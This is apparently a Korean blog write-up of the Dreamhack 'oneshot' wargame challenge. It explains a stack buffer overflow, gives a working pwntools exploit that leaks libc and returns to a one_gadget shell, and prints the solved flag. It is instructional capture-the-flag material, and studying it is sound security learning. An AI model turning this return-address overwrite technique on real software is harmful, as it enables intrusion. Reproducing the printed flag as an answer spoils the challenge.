---
title: "[Dreamhack] oneshot Write-Up"
date: 2026-12-04 21:09:39 +0900
categories: [CTF / Wargame, System Hacking]
tags: [dreamhack, system-hacking, bof, one-gadget, aslr, writeup]
toc: true
---

> 출력된 `stdout` 주소로 `libc_base`를 구하고, `check` 변수를 `0`으로 유지하면서 리턴 주소를 `one_gadget`으로 덮는 문제입니다. (원본 작성일: 2026-11-10)

## 1. 문제 정보

| 항목 | 내용 |
| :--- | :--- |
| **플랫폼** | Dreamhack |
| **URL** | <https://dreamhack.io/wargame/challenges/34> |
| **분야** | System Hacking |
| **파일** | `oneshot.c` (1KB) |

---

## 2. 분석

### 소스 코드 (`oneshot.c`)

```c
// gcc -o oneshot1 oneshot1.c -fno-stack-protector -fPIC -pie

#include <stdio.h>
#include <stdlib.h>
#include <signal.h>
#include <unistd.h>

void alarm_handler() {
    puts("TIME OUT");
    exit(-1);
}

void initialize() {
    setvbuf(stdin, NULL, _IONBF, 0);
    setvbuf(stdout, NULL, _IONBF, 0);
    signal(SIGALRM, alarm_handler);
    alarm(60);
}

int main(int argc, char *argv[]) {
    char msg[16];
    size_t check = 0;

    initialize();

    printf("stdout: %p\n", stdout);

    printf("MSG: ");
    read(0, msg, 46);

    if(check > 0) {
        exit(0);
    }

    printf("MSG: %s\n", msg);
    memset(msg, 0, sizeof(msg));
    return 0;
}
```

- `msg`는 16바이트인데 `read(0, msg, 46)`으로 46바이트를 입력받으므로 **BOF**가 발생한다.
- `check > 0`이면 즉시 `exit(0)`되므로, 오버플로우 시 `check` 자리는 반드시 `0`으로 채워야 한다.
- `gdb -q -batch -ex 'disassemble main' ./oneshot`으로 확인한 스택 구조는 `msg(16) + dummy(8) + check(8) + saved rbp(8) + ret` 순서였다.
- NX가 적용되어 스택 쉘코드를 실행할 수 없으므로 `one_gadget ./libc.so.6`으로 후보를 뽑아, `gdb`로 `ret` 직전 `[rsp+0x70] == NULL` 조건을 만족하는 `0xf1147`을 선택했다.

---

## 3. 익스플로잇 / 풀이

1. 프로그램이 출력하는 `stdout` 주소(`_IO_2_1_stdout_`)에서 오프셋을 빼 `libc_base`를 구한다.
2. `libc_base + 0xf1147`로 `one_gadget` 주소를 계산한다.
3. 24바이트 패딩(`msg + dummy`) 뒤에 `check = 0`, `saved rbp` 더미 8바이트, `one_gadget` 8바이트를 붙여 총 48바이트 페이로드를 만든다(`read`가 46바이트까지 읽지만 리턴 주소의 상위 2바이트는 `0x0000`이라 문제없음).

```python
from pwn import *

context.arch = "amd64"

elf = ELF("./oneshot")
libc = ELF("./libc.so.6")

p = remote("host3.dreamhack.games", 18513)

p.recvuntil(b"stdout: ")
leak = int(p.recvline().strip(), 16)
print("stdout leak :", hex(leak))

libc_base = leak - libc.symbols["_IO_2_1_stdout_"]
print("libc base   :", hex(libc_base))

one_gadget = libc_base + 0xf1147  # [rsp+0x70] == NULL 조건
print("one_gadget  :", hex(one_gadget))

payload = b"A" * 24         # msg(16) + dummy(8), 내용은 아무 값이나 상관없음
payload += p64(0)           # check 자리 -> 반드시 0 유지
payload += b"B" * 8         # saved rbp, 아무 값이나 상관없음
payload += p64(one_gadget)  # 리턴주소

print("payload len :", len(payload))

p.sendlineafter(b"MSG: ", payload)
p.interactive()
```

---

## 4. 실행 결과

쉘을 획득한 뒤 `ls`와 `cat flag`로 플래그를 읽었다.

### Flag (마우스를 올리면 확인 가능)

`DH{a6e74f669acffd69602b76c810c0516b}`{: .flag-spoiler }
